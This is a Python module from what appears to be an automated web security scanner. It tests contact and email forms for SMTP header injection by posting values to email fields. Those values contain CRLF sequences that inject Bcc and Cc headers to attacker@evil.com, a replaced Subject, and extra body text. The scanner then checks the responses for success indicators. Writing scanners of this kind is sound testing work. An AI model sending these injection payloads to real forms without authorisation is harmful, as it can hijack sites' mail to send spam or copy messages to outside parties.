"""Email/Header Injection Analyzer — tests for SMTP header injection in contact/email forms."""

from agents.analyzers.base_analyzer import BaseAnalyzer


class EmailInjectionAnalyzer(BaseAnalyzer):
    name = "Email Injection"
    category = "Email Injection"

    async def should_run(self, attack_surface) -> bool:
        for form in attack_surface.forms:
            fields = form.get("fields", [])
            for f in fields:
                fname = f.get("name", "") if isinstance(f, dict) else str(f)
                if any(kw in fname.lower() for kw in ["email", "to", "from", "subject", "cc", "bcc"]):
                    return True
        return False

    async def analyze(self, attack_surface, state, scan_id, target_url, email):
        client = await self.get_client()
        test_results = []

        email_injection_payloads = [
            ("test@test.com\r\nBcc: attacker@evil.com", "CRLF BCC injection"),
            ("test@test.com%0ABcc:attacker@evil.com", "Encoded BCC injection"),
            ("test@test.com\nCc: attacker@evil.com", "Newline CC injection"),
            ("test@test.com\r\nSubject: HACKED", "Subject injection"),
            ("test@test.com\r\n\r\nInjected body content", "Body injection"),
        ]

        try:
            for form in attack_surface.forms:
                action = form.get("action", "")
                fields = form.get("fields", [])
                if not action or not fields:
                    continue

                # Find email-related fields
                email_fields = []
                other_fields = []
                for f in fields:
                    fname = f.get("name", "") if isinstance(f, dict) else str(f)
                    if any(kw in fname.lower() for kw in ["email", "to", "from", "cc", "bcc"]):
                        email_fields.append(fname)
                    elif any(kw in fname.lower() for kw in ["subject", "message", "body", "content"]):
                        other_fields.append(fname)
                    else:
                        other_fields.append(fname)

                if not email_fields:
                    continue

                full_url = self.build_url(target_url, action)

                for payload, desc in email_injection_payloads:
                    form_data = {}
                    for ef in email_fields:
                        form_data[ef] = payload
                    for of in other_fields:
                        form_data[of] = "Phantom security test"

                    await self.emit_attempt(scan_id, action, "POST", "Email Injection", desc)

                    resp = await self.safe_post(client, full_url, data=form_data)
                    if not resp:
                        continue

                    body = resp.text.lower()
                    test_results.append({
                        "endpoint": action, "method": "POST",
                        "payload": payload,
                        "status": resp.status_code,
                        "body_snippet": body[:500],
                        "description": desc,
                    })

                    # Check for success indicators (email sent despite injection)
                    if resp.status_code in (200, 201):
                        success_indicators = ["sent", "success", "thank", "received", "submitted"]
                        if any(ind in body for ind in success_indicators):
                            await self.add_finding(state,
                                "Email Header Injection", "high",
                                action, "POST", payload,
                                f"Email form accepted header injection payload ({desc}) — HTTP {resp.status_code} with success indicator",
                                "CWE-93", email)
                            break

                    # Check for SMTP error (confirms processing)
                    smtp_errors = ["smtp", "mail()", "sendmail", "mailer", "phpmailer"]
                    if any(err in body for err in smtp_errors):
                        test_results[-1]["note"] = "SMTP error indicates email processing"

            await self.claude_analyze(scan_id, test_results, state, email)
        finally:
            await self.close_client()
